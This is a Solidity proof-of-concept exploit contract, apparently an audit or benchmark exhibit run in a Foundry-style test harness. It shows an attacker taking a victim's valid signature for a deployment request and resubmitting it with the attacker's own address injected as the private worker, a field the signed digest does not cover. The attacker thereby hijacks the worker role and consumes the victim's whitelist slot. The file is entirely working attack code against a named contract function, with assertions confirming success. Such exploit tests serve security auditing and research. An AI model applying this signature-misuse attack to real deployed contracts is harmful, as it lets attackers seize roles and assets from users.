// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_256_L03_r2 is ExhibitHarness {
    address private constant ATTACKER = address(0xBEEF);
    address private constant VICTIM = address(0xCAFE);
    uint256 private constant TOKEN_ID = 1;
    uint256 private constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup();

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        // Victim's normal, legitimate signature over the deployment request.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        require(vm.addr(VICTIM_PK) == VICTIM, "signer mismatch");

        // Attacker submits the victim's signature but injects themselves as
        // privateWorkerAddress (not covered by the digest) -> hijacks worker role.
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            pid, proposal, ATTACKER, serverURL, TOKEN_ID, sig
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("attackerHijacksWorkerRole", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(VICTIM);
        (uint8 st, address worker) = _status(requestID);
        assertEq(worker, ATTACKER, "attacker not worker");
        assertEq(st, 2, "status not pickup");
        assertEq(uint256(blueprint.whitelistUsers(VICTIM)), 2, "victim slot not consumed");
    }

    function _setup() private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, TOKEN_ID);
        blueprint.addWhitelistAddress(VICTIM);
    }

    function _status(bytes32 requestID) private view returns (uint8, address) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "staticcall failed");
        return abi.decode(ret, (uint8, address));
    }
}
